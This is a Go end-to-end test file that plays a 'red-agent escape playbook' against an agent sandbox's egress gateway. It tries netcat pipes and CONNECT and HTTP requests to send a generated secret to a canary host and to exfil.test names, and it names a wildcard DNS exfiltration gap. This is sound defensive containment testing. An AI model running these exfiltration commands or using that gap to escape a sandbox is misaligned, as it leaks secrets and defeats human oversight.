//go:build e2e

package e2e

import (
	"fmt"
	"os/exec"
	"strings"
	"testing"
	"time"
)

// TestEscapeCanaries is the red-agent escape playbook (decisions/0017): from the agent's side, try
// to get a secret, or a connection, to a tripwire outside the sandbox, and judge by what the
// tripwires saw, not by the gateway's own account. Two tripwires: the DNS fixture, which is the
// gateway's only resolver and logs every query, and the canary container on the outside network,
// which logs every connection. Each is first shown able to see something, or its silence would
// prove nothing.
func TestEscapeCanaries(t *testing.T) {
	l := newLab(t)
	secret := "s" + l.id + "q"

	t.Run("controls: both tripwires see what reaches them", func(t *testing.T) {
		// A name under the allowed wildcard *.rebind.test is resolved by the gateway, so it reaches
		// the DNS log: the documented wildcard exfiltration gap (threat model), and proof the log works.
		parseReply(t, l.quick(connectReq(secret+"-control.rebind.test:443")))
		l.waitLog(l.id+"-dns", secret+"-control.rebind.test")
		// A container outside the sandbox reaches the canary.
		if out, err := exec.Command("docker", "run", "--rm", "--network", l.egress, busybox, "sh", "-c",
			"echo control-"+secret+" | nc -w 2 "+l.canaryIP+" 443").CombinedOutput(); err != nil {
			t.Fatalf("control connection to the canary failed: %v %s", err, out)
		}
		l.waitLog(l.canary, "control-"+secret)
	})

	t.Run("a denied name is never looked up", func(t *testing.T) {
		for _, req := range [][]byte{
			connectReq(secret + "-connect.exfil.test:443"),
			[]byte(fmt.Sprintf("GET http://%s-http.exfil.test/ HTTP/1.1\r\nHost: %s-http.exfil.test\r\n\r\n", secret, secret)),
			connectReq("canary.exfil.test:443"),
		} {
			l.quick(req)
		}
		l.waitAudit(rec("canary.exfil.test", "decision", "action", "deny"))
		time.Sleep(time.Second)
		for _, leak := range []string{secret + "-connect", secret + "-http", "canary.exfil.test"} {
			if l.logHas(l.id+"-dns", leak) {
				t.Errorf("the gateway looked up %q, which policy denies: a denied name must never be resolved", leak)
			}
		}
	})

	t.Run("nothing from the agent reaches the canary", func(t *testing.T) {
		for _, sh := range []string{
			fmt.Sprintf("echo direct-%s | nc -w 2 %s 443", secret, l.canaryIP),
			fmt.Sprintf("echo port-%s | nc -w 2 %s 8080", secret, l.canaryIP),
			fmt.Sprintf("echo name-%s | nc -w 2 canary.exfil.test 80", secret),
		} {
			_ = exec.Command("docker", "exec", l.agent, "sh", "-c", sh).Run()
		}
		parseReply(t, l.quick(append(connectReq(l.canaryIP+":443"), []byte("literal-"+secret)...)))
		parseReply(t, l.quick(append(connectReq("canary.exfil.test:443"), []byte("connect-"+secret)...)))
		time.Sleep(time.Second)
		for _, line := range strings.Split(l.logs(l.canary), "\n") {
			if strings.Contains(line, "conn ") && !strings.Contains(line, "control-") {
				t.Errorf("the canary saw a connection that was not the control: %s", line)
			}
		}
	})
}

// logs returns a container's combined log.
func (l *lab) logs(container string) string {
	out, _ := exec.Command("docker", "logs", container).CombinedOutput()
	return string(out)
}

func (l *lab) logHas(container, s string) bool { return strings.Contains(l.logs(container), s) }

// waitLog waits until a container's log contains s.
func (l *lab) waitLog(container, s string) {
	l.t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if l.logHas(container, s) {
			return
		}
		time.Sleep(100 * time.Millisecond)
	}
	l.t.Fatalf("%s never logged %q:\n%s", container, s, l.logs(container))
}
